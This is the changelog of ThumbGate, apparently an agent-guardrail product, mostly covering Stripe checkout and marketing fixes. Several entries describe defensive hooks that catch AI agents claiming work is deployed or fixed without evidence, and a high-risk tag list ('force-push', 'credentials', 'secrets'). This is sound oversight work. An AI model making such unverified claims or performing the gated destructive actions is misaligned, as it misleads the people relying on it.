  2026-05-19 audit found 2,210 of 2,251 lifetime Stripe Checkout sessions (98%) were zombies — expired, no email, no payment attempt. Root cause: the interstitial HTML renders a `<a href="/checkout/pro?confirm=1...">` link for the "Pay $19/mo with Stripe →" CTA, and bot crawlers discovered/followed it, bypassing the bot-deflection check on raw GETs and triggering Stripe session creation per crawl.

  Two-layer fix:
  1. **Server-side:** bot UA + `confirm=1` (alone) no longer treated as confirmed checkout — deflects back to the interstitial. POST requests still proceed (form submissions). A `customer_email` query param also bypasses the bot check, because no real crawler fabricates customer emails on discovered URLs.

  2. **HTML-side:** the confirm link in the interstitial now carries `rel="nofollow noindex"` so well-behaved crawlers (Google, Bing, ClaudeBot, GPTBot) stop following it in the first place.

  Expected outcome: 30d Stripe session count should drop from ~250 zombies/mo to humans-only volume.

## 1.21.2

### Patch Changes

- Publish the Claude Code init/statusline fix from #2233: `thumbgate init` now detects Claude Code through the canonical hook installer, hook-runtime fast paths preserve explicit subcommands such as `statusline-render`, `thumbgate --version` works, and the default Claude statusline stays compact with dashboard, lesson, branch, and PR details behind `THUMBGATE_STATUSLINE_VERBOSE=1`.

## 1.19.0

### Minor Changes

- [#1982](https://github.com/IgorGanapolsky/ThumbGate/pull/1982) [`994fa11`](https://github.com/IgorGanapolsky/ThumbGate/commit/994fa11635b8450890bbb79446dc4dfaef8dab23) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add AI deployment readiness positioning, SEO guide, and sprint conversion surfaces for production agent rollout buyers.

- [#1936](https://github.com/IgorGanapolsky/ThumbGate/pull/1936) [`1d9786a`](https://github.com/IgorGanapolsky/ThumbGate/commit/1d9786a48e2cf81134aa1f7d336d4a9aa94f643c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a Branch Contamination Guard (workflow + `scripts/audit-pr-bot-contamination.js`) that fails fast when a PR contains commits authored by the bare `actions@github.com` identity (NOT the registered `github-actions[bot]`) that drop > 100 lines of new files onto a non-automation branch. Catches the failure mode that turned PR [#1910](https://github.com/IgorGanapolsky/ThumbGate/issues/1910) (a 21-line `/go/teams` redirector fix) into a 4-hour pipeline grind: a 693-line `scripts/feedback_quality_eval.py` got committed onto its branch by off-script tooling and tanked SonarCloud's coverage gate (9% on new code). Skips audit cleanly on automation-owned branches (`auto/`, `agent/`, `claude/`, `codex/`, `dependabot/`, `renovate/`). 7 regression tests including one that re-plays the actual `bee4938a` commit.

- [#1989](https://github.com/IgorGanapolsky/ThumbGate/pull/1989) [`e87299d`](https://github.com/IgorGanapolsky/ThumbGate/commit/e87299de1bb748370fecc330ee67acea2675faff) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Eliminate zombie Stripe sessions: render the `/checkout/pro` interstitial for every non-confirmed GET (bot OR human), not only bot traffic. Before this change a raw GET on `/checkout/pro` 302'd straight to a fresh `cs_live_*` Stripe session — which is what created the 50-zombie-sessions / 0-paid pattern surfaced 2026-05-13 (every crawler, every link-preview fetcher, every confused human GET generated a real Stripe session before any context, email, or button click). After: only `POST` or `?confirm=1` creates a Stripe session. Humans clicking the "Pay $19/mo with Stripe →" button on the interstitial supply `confirm=1` on the next hop, so the conversion path is preserved — they just see what they're paying for before Stripe asks for the card. Telemetry change: when the visitor is not bot-classified, the event fires as `checkout_interstitial_view` instead of `checkout_bot_deflected`, so funnel reports can distinguish bot deflection from intentional human views.

- [#1982](https://github.com/IgorGanapolsky/ThumbGate/pull/1982) [`994fa11`](https://github.com/IgorGanapolsky/ThumbGate/commit/994fa11635b8450890bbb79446dc4dfaef8dab23) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add tokenizer-brittleness model benchmarking for byte-level robustness across malformed JSONL, Unicode confusables, stack traces, SQL, secrets, paths, and code-symbol-heavy inputs.

- [#1972](https://github.com/IgorGanapolsky/ThumbGate/pull/1972) [`a4a1267`](https://github.com/IgorGanapolsky/ThumbGate/commit/a4a12670a70a918dcb840dab4a5654ae32e3ff95) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add federal agency positioning surface (`docs/FEDERAL.md`, `public/federal.html`, `/federal` route) so SBIR / agency / SI evaluators land on a dedicated page rather than the developer-focused home page. Page is pilot-ready posture only — no FedRAMP claim, no speculative compliance badges. The technical brief maps existing ThumbGate capabilities to NIST 800-53 Rev 5 controls (AC-3, AC-6, AU-2/3/12, CM-3, CM-7, IR-4, RA-5, SI-4, SI-7) and to OMB M-24-10 / EO 14110 inventory and risk-management requirements; defines a two-profile deployment model (public open source unchanged, `THUMBGATE_DEPLOY=gov` mode in ThumbGate-Core for on-prem / GovCloud / Azure Government installs); pins five architectural invariants protecting the developer install path. Two new regression tests added to `tests/public-core-boundary.test.js`: federal lead-gen files must exist, and federal behavior must gate on `THUMBGATE_DEPLOY=gov` only (no env-var sprawl). Route accepts `/federal`, `/federal.html`, `/government`, `/gov` and flows through `servePublicMarketingPage` for UTM attribution on agency arrivals.

- [#1884](https://github.com/IgorGanapolsky/ThumbGate/pull/1884) [`a46b371`](https://github.com/IgorGanapolsky/ThumbGate/commit/a46b3718d73c24618cc774f81dff9ecda891022b) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - `/health` and `/healthz` no longer return `status: 'ok'` unconditionally. Each endpoint now probes the relevant downstream subsystem and returns HTTP 503 + `status: 'degraded'` with a per-check breakdown when any probe fails. `/health` verifies feedback-dir writability, hosted-config app-origin, and build-metadata SHA presence. `/healthz` verifies feedback-log + memory-log directories are writable. Backward-compatible payload shape: existing fields preserved, `checks: {}` added. Uptime monitors now detect real service degradation instead of just process liveness.

- [#1981](https://github.com/IgorGanapolsky/ThumbGate/pull/1981) [`d3d3257`](https://github.com/IgorGanapolsky/ThumbGate/commit/d3d32572fb544ac07cf0d26deac41136057162d2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship the high-ROI bundle from the 2026-05-13 revenue-ROI critique. Four code-side improvements ranked by revenue ROI, plus one positioning doc:
  - **[#4](https://github.com/IgorGanapolsky/ThumbGate/issues/4) Deploy-verification GitHub Action** (`.github/workflows/deploy-verify.yml`) — triggers on push to main, waits 180s for Railway rebuild, curls `/health` for expected version, curls `/dashboard` for sentinel string, samples any `public/learn|guides|compare/*.html` routes added in the diff, posts a green/red comment on the merging PR. Ends the recurring "did it actually deploy?" trust-burn pattern. The Deployment Verification Gate from CLAUDE.md was manual; now it's automated.

  - **[#2](https://github.com/IgorGanapolsky/ThumbGate/issues/2) Plausible custom funnel events** (`scripts/plausible-server-events.js` + 3 server-side fires in `src/api/server.js`) — emits `Checkout Pro Viewed` / `Checkout Pro Email Submitted` / `Checkout Pro Stripe Redirect Started` to the Plausible events API alongside the existing JSONL telemetry. Fire-and-forget, 2s timeout, opt-out via `THUMBGATE_PLAUSIBLE_DISABLE=1` or `DO_NOT_TRACK=1`. Closes the "0/50 checkouts and we don't know why" visibility gap — the three transitions now show up in the same dashboard where pageviews already live, exposing exactly where the funnel drops (landing → email → Stripe → paid).

  - **[#1](https://github.com/IgorGanapolsky/ThumbGate/issues/1) Activation telemetry** (`scripts/activation-tracker.js` + hook in `scripts/feedback-loop.js`) — anonymous `activation_first_rule_promoted` ping the first time a prevention rule auto-promotes for an install. Payload: `installId` + `daysToFirstRule` + `visitorType` (ci|owner|real_user) + `promotionCount` + `totalGates`. Idempotent via marker file under `~/.thumbgate/activation/`. Critical metric for the v1.17.0 free-tier-opening experiment: % of `npx thumbgate init` runs that produce a first auto-promoted rule within 24h. Respects existing telemetry opt-outs.

  - **[#5](https://github.com/IgorGanapolsky/ThumbGate/issues/5) Anti-claim Stop hook** (`scripts/hook-stop-anti-claim.js` registered in `.claude/settings.json`) — scans the assistant's most recent turn for completion-claim wording ("is live", "deployed", "fixed", "ready", "shipped"). If the same turn lacks a proof tool call (`curl`, `gh pr view`, `gh api`, `npm test`, `node --test`, `Bash(...)`, `Read(...)`), prints a system reminder for the next turn. ThumbGate-on-ThumbGate dogfood — the harness now enforces the anti-lying directive that CLAUDE.md asks for but didn't enforce. Informational (never hard-blocks), so the agent corrects mid-conversation rather than losing the turn.

  - **Databricks positioning brief** (`docs/DATABRICKS.md`) — composition map showing how ThumbGate composes with MLflow / Unity Catalog / Mosaic AI / Vector Search without claiming integration. Cheap pre-LOI artifact so "they call out Databricks exposure" RFP / recruiter conversations have a credible answer. Same pulled-by-demand sequencing as `docs/FEDERAL.md`.

  New tests: `tests/plausible-server-events.test.js` (10), `tests/activation-tracker.test.js` (5), `tests/hook-stop-anti-claim.test.js` (10). All pass locally.

- [#1982](https://github.com/IgorGanapolsky/ThumbGate/pull/1982) [`994fa11`](https://github.com/IgorGanapolsky/ThumbGate/commit/994fa11635b8450890bbb79446dc4dfaef8dab23) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add an interaction-model runtime layer with normalized event JSONL, replayable workflow state, foreground claim gates, and background verification recommendations.

- [#2062](https://github.com/IgorGanapolsky/ThumbGate/pull/2062) [`7e3bbff`](https://github.com/IgorGanapolsky/ThumbGate/commit/7e3bbff524941cd839df6d5978dbb7b0d95fb2d0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - refactor(python): elevate Thompson feedback logic with OOP and pytest. Migrates the Bayesian reliability model to use Python dataclasses and adds a comprehensive \`pytest\` suite.

- [#1919](https://github.com/IgorGanapolsky/ThumbGate/pull/1919) [`aba7c4e`](https://github.com/IgorGanapolsky/ThumbGate/commit/aba7c4e4be8bba6d2600142176f8b482fd9807af) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/stripe-bootstrap-saas-catalog.js` + dispatch workflow that idempotently creates the **full ThumbGate paid catalog** in Stripe Live: persistent `ThumbGate Pro` / `Team` / `Free` SaaS products plus the 5 one-off SKUs currently sold via hardcoded `buy.stripe.com` URLs in `src/api/server.js` (`First Failure Rule` $1, `Quick Read` $19, `Workflow Teardown` $99, `Sprint Diagnostic` $499, `Workflow Sprint` $1,500). Each one-off also gets an auto-generated Payment Link (active=true, `metadata.thumbgate_lookup_key` keyed for idempotency), and the workflow summary prints the new `buy.stripe.com/...` URLs so a follow-up PR can swap the hardcoded constants in `server.js`. Why: the dashboard Product Catalog currently shows only legacy consulting SKUs — no ThumbGate-branded rows — which blocks the Stripe Customer Portal plan-switcher and prevents Payment Links from sitting on stable prices. Keyed by `metadata.thumbgate_tier` + lookup_keys; re-runs converge. Workflow is `workflow_dispatch`-only with a `dry_run` input that defaults to `true`.

- [#1925](https://github.com/IgorGanapolsky/ThumbGate/pull/1925) [`fc1a21a`](https://github.com/IgorGanapolsky/ThumbGate/commit/fc1a21afde1122e6de4cac79016339b5afbcae24) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `/terms` and `/support` public HTML pages (sibling to existing `/privacy`). Required so Stripe's Business → Public details form can be fully populated — "Terms of service URL" and "Customer support URL" both currently 401 on thumbgate.ai. The terms page covers payment, refunds (7-day Pro/Team window, refund-on-request for one-offs), acceptable use, warranty disclaimer, limitation of liability, and governing law. The support page surfaces email, GitHub Issues, the `/health` status path, refund instructions, and a security-disclosure note. Both pages cross-link to each other and `/privacy` to keep the legal triangle navigable.

### Patch Changes

- [#1982](https://github.com/IgorGanapolsky/ThumbGate/pull/1982) [`994fa11`](https://github.com/IgorGanapolsky/ThumbGate/commit/994fa11635b8450890bbb79446dc4dfaef8dab23) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add agent-native memory scope readiness checks that require entity, project, process, and session identifiers before multi-user memory retrieval.

- [#1946](https://github.com/IgorGanapolsky/ThumbGate/pull/1946) [`2b72f9c`](https://github.com/IgorGanapolsky/ThumbGate/commit/2b72f9c5c99dba2a6b1424b098b0cd7c7ab7e59a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `/learn/from-prototype-to-production` build-log article (70-day init→v1.17.0 timeline with real npm download numbers, five hard-won lessons, and an honest `$0 cold-traffic revenue` admission). Listed in the `/learn` article grid and Schema.org `ItemList` at position 6 so the new post is discoverable from the Learn index and reachable through structured-data crawlers.

- [#1981](https://github.com/IgorGanapolsky/ThumbGate/pull/1981) [`d3d3257`](https://github.com/IgorGanapolsky/ThumbGate/commit/d3d32572fb544ac07cf0d26deac41136057162d2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Emit a `stripe_redirect_started` telemetry event in `src/api/server.js` immediately before the 302 to a real Stripe Checkout URL fires, carrying the same attribution payload (`installId`, `acquisitionId`, `visitorId`, `sessionId`, `traceId`, `stripeSessionId`, UTM + creator + community + offer/cta context) as `checkout_bootstrap`. Closes the funnel-observability gap between `checkout_bootstrap` (intent declared) and `/success` (payment completed): a buyer who reaches `checkout_bootstrap` but never produces `stripe_redirect_started` means the Stripe session create failed; one who reaches `stripe_redirect_started` but never `/success` means they bounced from the Stripe-hosted page. Both drops are now individually measurable.

- [#1846](https://github.com/IgorGanapolsky/ThumbGate/pull/1846) [`b793a66`](https://github.com/IgorGanapolsky/ThumbGate/commit/b793a66b2ae4417c27237741822d590c38deafb9) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bump @anthropic-ai/sdk from 0.92.0 to 0.95.2 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.

- [#1981](https://github.com/IgorGanapolsky/ThumbGate/pull/1981) [`d3d3257`](https://github.com/IgorGanapolsky/ThumbGate/commit/d3d32572fb544ac07cf0d26deac41136057162d2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - `scripts/hook-stop-verify-deploy.sh` now hard-blocks the agent's turn when the response contains a deploy claim ("deployed", "shipped", "live in production", "in prod", "production-ready", etc.) without evidence in the same message — a curl to the production host, a `buildSha` string, a `/health` JSON-style version field, an HTTP 200 from the production host, or the verify-deploy-comment workflow's "Deploy verified" sentinel. Previously the hook only printed a warning, which was repeatedly ignored. The block contract matches `hook-stop-pr-thread-check.sh`: a JSON `decision: block` is emitted on stdout. Adds `tests/hook-stop-verify-deploy.test.js` (14 cases) to pin the regex + evidence patterns.

- [#1904](https://github.com/IgorGanapolsky/ThumbGate/pull/1904) [`9d575e5`](https://github.com/IgorGanapolsky/ThumbGate/commit/9d575e559700ba24bc429e724f3b16941a4e13d4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Stop crawler / link-preview traffic from inflating the checkout-start metric and creating zombie Stripe sessions. Stripe API shows 50 sessions created in last 24h, **0 paid, 0 email captured** — a signature of bot/preview fetches not human buyers. Two fixes: (a) add `rel="nofollow noopener noreferrer" target="_blank"` to all `<a href="https://buy.stripe.com/...">` anchors on landing surfaces (7 anchors updated across `public/index.html`, `public/guide.html`, `public/pro.html`), so search engines + social-preview fetchers stop following them and creating sessions; (b) add `Disallow: /checkout/` and `Disallow: /v1/billing/` to `robots.txt` for both default `User-agent: *` and the explicit AI-crawler stanzas. Real humans still reach checkout via JS-driven button clicks, which crawlers don't execute.

- [#1974](https://github.com/IgorGanapolsky/ThumbGate/pull/1974) [`6402631`](https://github.com/IgorGanapolsky/ThumbGate/commit/6402631c4278933b36af47a206bc1985fe431004) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Patch protobufjs security advisories and sanitize social publisher log output.

- [#1982](https://github.com/IgorGanapolsky/ThumbGate/pull/1982) [`994fa11`](https://github.com/IgorGanapolsky/ThumbGate/commit/994fa11635b8450890bbb79446dc4dfaef8dab23) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Tighten CLI log sanitization for social publishing and revenue watcher output.

- [#2053](https://github.com/IgorGanapolsky/ThumbGate/pull/2053) [`b17d18f`](https://github.com/IgorGanapolsky/ThumbGate/commit/b17d18f3d8bde7877e2cfa6c0e68fb3f03d4d531) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Drop the hardcoded `Stripe-Version: 2025-09-30.acacia` header from `scripts/stripe-bootstrap-saas-catalog.js`. That version doesn't exist — Stripe rejected every request with HTTP 400 "Invalid Stripe API version" when the freshly-merged catalog bootstrap was first dispatched. Removing the explicit header so requests use the version pinned to the account, which is Stripe's documented correct default.

- [#2065](https://github.com/IgorGanapolsky/ThumbGate/pull/2065) [`dc9e4c1`](https://github.com/IgorGanapolsky/ThumbGate/commit/dc9e4c12171c8a20ceba898c47c3cd5980cb5e8f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(marketing): surface Rob May / The New Stack social proof on the hero + README.

  Adds a `<figure>` blockquote on `public/index.html` and a matching quote block under the badges in `README.md`. Quote is from Rob May (CEO, Neurometric AI), as published in [The New Stack](https://thenewstack.io/claude-code-agent-view/) — May 2026 — on Anthropic's Claude Code Agent View. Pure third-party validation of ThumbGate's thesis on a high-credibility outlet read by our buyer ICP.

## 1.18.0

### Minor Changes

- [#1877](https://github.com/IgorGanapolsky/ThumbGate/pull/1877) [`879e8bf`](https://github.com/IgorGanapolsky/ThumbGate/commit/879e8bf77b536d3e0f64d3640944645277f48df1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix the actual conversion leak: rewrite the `/checkout/pro` interstitial from a 7-option paradox-of-choice page ("Choose the right paid path. Book $499 diagnostic / Start $1500 sprint / Pay in Stripe / Pay $99 teardown / Pay $19 quick read / Pay $1 first rule / Send workflow first / See options") into a focused Pro confirmation page with trust signals ("Start ThumbGate Pro $19/mo" + 4 verified-customer trust bullets + a single primary "Pay $19/mo with Stripe →" button), with the other 6 paid paths collapsed into a `<details>` "Other paid paths" disclosure. Remove the `confirm=1` bypass from the landing-page Upgrade-to-Pro link so the buyer sees the trust handoff before hitting the bare Stripe form. Verified funnel: 297 checkout starts → 4 paid in 30d (1.3%, vs. 5-15% industry norm) — this addresses the actual leak the audits kept pointing at.

- [#1910](https://github.com/IgorGanapolsky/ThumbGate/pull/1910) [`4a0fbdb`](https://github.com/IgorGanapolsky/ThumbGate/commit/4a0fbdbe1971162c2c3cd85cd4ab19f282ab45e5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `/go/teams` to the tracked-link redirector — was returning HTTP 404 + "Tracked link not found" since the slug wasn't registered in `TRACKED_LINK_TARGETS`. Real impact: Aiventyx marketplace's Teams listing (5 clicks on 8 views ≈ 62% CTR — our strongest-performing external listing) had every click landing on a 404 page after our integrator swapped to the canonical `https://thumbgate.ai/go/teams?utm_source=aiventyx&...` URL. Now redirects to `/checkout/pro` with `plan_id=team&seat_count=3&billing_cycle=monthly` defaults — the 3-seat ($147/mo) self-serve Stripe Team checkout path. UTM params from caller flow through (Aiventyx-attributed clicks remain traceable end-to-end into Stripe). Two regression tests added pinning the redirect contract.

- [#1881](https://github.com/IgorGanapolsky/ThumbGate/pull/1881) [`28aefae`](https://github.com/IgorGanapolsky/ThumbGate/commit/28aefae44ef7d3f8bf029bad91cc6b3f98e9105f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix the activation loop: a single 👎 now auto-promotes a working gate. Lowered `WARN_THRESHOLD` in `scripts/auto-promote-gates.js` from `2 → 1`. Block escalation (`BLOCK_THRESHOLD = 3`) is unchanged, so noise doesn't auto-hard-block. Also expands `HIGH_RISK_TAGS` in `scripts/feedback-to-rules.js` to match the tag vocabulary `inferSemanticTags()` actually emits (`destructive`, `force-push`, `delete`, `drop`, `production`, `database`, `payment`, `credentials`, `secrets`, `data-loss`, etc.) so the high-risk-tag fast-path also triggers on first capture for matching destructive patterns. Cold-buyer experience was: install → give 1 👎 → "No domain has reached the threshold (2) yet" → bail. After this fix: install → give 1 👎 → gate `auto-*` with `action: warn` is live, visible in `npx thumbgate gate-stats`. Updates `tests/auto-promote-gates.test.js` to pin the new 1/3 contract.

- [#1877](https://github.com/IgorGanapolsky/ThumbGate/pull/1877) [`879e8bf`](https://github.com/IgorGanapolsky/ThumbGate/commit/879e8bf77b536d3e0f64d3640944645277f48df1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Open the Team-tier self-serve checkout path. The Stripe price ID (`STRIPE_PRICE_ID_TEAM_MONTHLY`), the server-side checkout session creator, and the `plan_id=team&seat_count=N` URL routing were already fully wired — the landing page just hadn't exposed a button. The Team pricing card now leads with **"Start 3-seat Team — $147/mo"** (a direct `/checkout/pro` link that creates a Stripe subscription session via the existing `createCheckoutSession` flow), with the Workflow Hardening Sprint intake demoted to a secondary qualification path. Engineering Managers can now swipe a card without booking a sales call.

### Patch Changes

- [#1878](https://github.com/IgorGanapolsky/ThumbGate/pull/1878) [`e788db7`](https://github.com/IgorGanapolsky/ThumbGate/commit/e788db79426cbad60f2f583068ed393da0d817ce) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `docs/marketing/buyer-leads-2026-05-11.md`: 16 named GitHub-user leads with verifiable issue quotes, tier classification (Pro / Team / Sprint), and personalized 3-sentence reply drafts. Built from `gh api search/issues` queries against four failure patterns ThumbGate solves: agent destructive ops, hallucinated content/imports, force-push/branch-rename mistakes, and PreToolUse hook gaps. CEO-only outreach (auto-posting still locked per 2026-04-21 directive); UTM tagging scheme defined for per-lead conversion attribution.

- [#1380](https://github.com/IgorGanapolsky/ThumbGate/pull/1380) [`734f5e6`](https://github.com/IgorGanapolsky/ThumbGate/commit/734f5e60a69e91bbe3a368b87356732c7a6b4fd4) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bump @huggingface/transformers from 4.1.0 to 4.2.0 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.

- [#1845](https://github.com/IgorGanapolsky/ThumbGate/pull/1845) [`85d640f`](https://github.com/IgorGanapolsky/ThumbGate/commit/85d640f86723860942568aaa51e1132afb388892) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bump @changesets/changelog-github from 0.6.0 to 0.7.0 to keep the shipped build and test dependency set current under ThumbGate's audited release flow.

- [#1910](https://github.com/IgorGanapolsky/ThumbGate/pull/1910) [`4a0fbdb`](https://github.com/IgorGanapolsky/ThumbGate/commit/4a0fbdbe1971162c2c3cd85cd4ab19f282ab45e5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add an offline feedback-quality eval that reports JSONL signal quality, SQLite lesson coverage, and LanceDB retrieval-export metrics without adding runtime ML dependencies.

- [#1527](https://github.com/IgorGanapolsky/ThumbGate/pull/1527) [`58e63d4`](https://github.com/IgorGanapolsky/ThumbGate/commit/58e63d4d377b9b5cb5579c11ac6dd4719a189221) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Clarify the GTM operator handoff by surfacing aggregate GitHub-ready prospect counts and explaining how GitHub leads are split across self-serve, production-rollout, and seed-stage buckets.

- [#1522](https://github.com/IgorGanapolsky/ThumbGate/pull/1522) [`7b87c81`](https://github.com/IgorGanapolsky/ThumbGate/commit/7b87c8174d4026191a5e399d6e8f70e2a99b502d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a flat marketplace submission sheet to the GTM revenue loop so operator-ready listing surfaces can be exported from the same evidence-backed copy pack and variant metadata.

- [#1877](https://github.com/IgorGanapolsky/ThumbGate/pull/1877) [`879e8bf`](https://github.com/IgorGanapolsky/ThumbGate/commit/879e8bf77b536d3e0f64d3640944645277f48df1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Rewrite the Pro pricing card from feature-bullets to outcome-claims. Each bullet now leads with what the buyer gets ("Block every repeat mistake", "Never re-explain a correction", "Ship hardened agents to production") before stating the mechanism that delivers it. Sub-headline tightened from "For builders who want proof, exports, and unlimited local learning" to "Stop paying tokens to re-correct the same agent mistake across sessions." Tier label simplified from "Solo Pro" to "Pro" — solo-buyer framing was a self-imposed ceiling. All existing test substrings preserved.

- [#1901](https://github.com/IgorGanapolsky/ThumbGate/pull/1901) [`ff9b17a`](https://github.com/IgorGanapolsky/ThumbGate/commit/ff9b17ad832c3ffc14d5283ae4a609ce2eef65e4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fail confirmed revenue email dispatches when Resend rejects the send. This prevents revenue workflows from recording a successful run when the provider returns an API error such as an unverified sender domain.

## 1.17.0

### Minor Changes

- [#1869](https://github.com/IgorGanapolsky/ThumbGate/pull/1869) [`3ae83c4`](https://github.com/IgorGanapolsky/ThumbGate/commit/3ae83c43e2ab5b1a39233e7ca02fe64c8a9d4c20) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Free tier now grants unlimited feedback captures and up to 5 active auto-promoted prevention rules (previously 3 lifetime captures + 1 rule). The hard 3-capture wall blocked habit formation; this opens the daily-use lane while keeping the dashboard, recall, lesson search, unlimited rules, and DPO export gated to Pro.

### Patch Changes

- [#1805](https://github.com/IgorGanapolsky/ThumbGate/pull/1805) [`dd324fd`](https://github.com/IgorGanapolsky/ThumbGate/commit/dd324fda27ac3e81bccaef2e786f409b2dc441c6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Enable Ralph Loop to auto-publish a bounded set of safe Bluesky replies during scheduled engagement runs while leaving risky replies in the review draft queue.

- [#1807](https://github.com/IgorGanapolsky/ThumbGate/pull/1807) [`013be4c`](https://github.com/IgorGanapolsky/ThumbGate/commit/013be4c272dff0e4c2103284e56c68804b1d25b9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add VS Code/Open VSX, Antigravity-compatible, and JetBrains plugin distribution assets.

- [#1817](https://github.com/IgorGanapolsky/ThumbGate/pull/1817) [`8ad7f56`](https://github.com/IgorGanapolsky/ThumbGate/commit/8ad7f565bd037a9453418a4244836ad2f74c4a1d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a pure-CSS animated terminal block-demo to the hero. Loops on its own (no click-to-play), types `git push --force origin main`, then shows ThumbGate blocking the action with the rule name, reason, and a suggested fix. Honors `prefers-reduced-motion`. The existing 90-second walkthrough video stays below as the longer-form CTA.

- [#1866](https://github.com/IgorGanapolsky/ThumbGate/pull/1866) [`65e563e`](https://github.com/IgorGanapolsky/ThumbGate/commit/65e563ee2533661ff3999d275f37d6d423b3634a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix three broken navigation paths on the homepage: the ThumbGate logo link (`href="#"` → `/`), the header "Install Free" button (was pointing at the ChatGPT GPT redirect; now points at the actual install flow), and the hero + final "Install Free CLI" buttons (now copy `npx thumbgate init` to clipboard inline with visible "Copied ✓" feedback, instead of redirecting to `/guide` where buyers perceive "nothing happened").

- [#1871](https://github.com/IgorGanapolsky/ThumbGate/pull/1871) [`68108a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/68108a61cc258ed08ebc2e5e967b697e99385cce) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Drop "Max Smith KDP LLC" from public landing + blog footers and Schema.org publisher metadata. "KDP" reads as Kindle Direct Publishing to enterprise buyers evaluating an agent governance tool, and the trust hit is quiet but consistent. Now reads "© 2026 ThumbGate · MIT License".

- [#1873](https://github.com/IgorGanapolsky/ThumbGate/pull/1873) [`88ac1b4`](https://github.com/IgorGanapolsky/ThumbGate/commit/88ac1b44620e6357a7afaa1d2e9f44a24f2faee0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Swap landing hero secondary CTA from "Pay $499 diagnostic" to "Get Pro — $19/mo". Cold-visitor conversion: the natural hero pair is Install Free + the $19/mo self-serve path. The $499 diagnostic still ships via the Workflow Hardening Sprint intake panel below the hero, so high-ticket service buyers still have a clear path.

- [#1855](https://github.com/IgorGanapolsky/ThumbGate/pull/1855) [`75d154f`](https://github.com/IgorGanapolsky/ThumbGate/commit/75d154f3338ecc9112eb0f9d8c4eb504bd62affe) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Hide visible-text leak on thumbgate.ai: analytics CTA IDs (`hero_workflow_sprint_diagnostic_checkout`, `workflow_sprint_checkout_started`, etc.) and raw HTML attribute names (`id=`, `name=`, `data-team-intake-form`) were rendering as plain `<p>` body paragraphs. Moved into a `hidden` block — strings stay in HTML for regex tests, nothing renders to visitors.

- [#1844](https://github.com/IgorGanapolsky/ThumbGate/pull/1844) [`af9de4e`](https://github.com/IgorGanapolsky/ThumbGate/commit/af9de4e72bf3cda1ac5a50768247154647348cf0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix public landing and marketing link hygiene by adding route aliases for legacy public URLs, preventing empty revenue links, and removing unsupported pricing, traction, and guarantee claims from public copy.

- [#1873](https://github.com/IgorGanapolsky/ThumbGate/pull/1873) [`88ac1b4`](https://github.com/IgorGanapolsky/ThumbGate/commit/88ac1b44620e6357a7afaa1d2e9f44a24f2faee0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add live npm weekly-downloads badge to the landing hero trust bar. Real momentum (verifiable via shields.io against `npm/dw/thumbgate`) replaces a vague "MIT open source" pill as the leading trust signal. Auto-updates as installs grow — no manual copy edits required.

- [#1808](https://github.com/IgorGanapolsky/ThumbGate/pull/1808) [`3650374`](https://github.com/IgorGanapolsky/ThumbGate/commit/36503740e787db6c1da0e9ef9905f3ce30bc035d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Persist Bluesky prospect dedupe state across Ralph Loop runs so scheduled engagement does not requeue the same prospects.

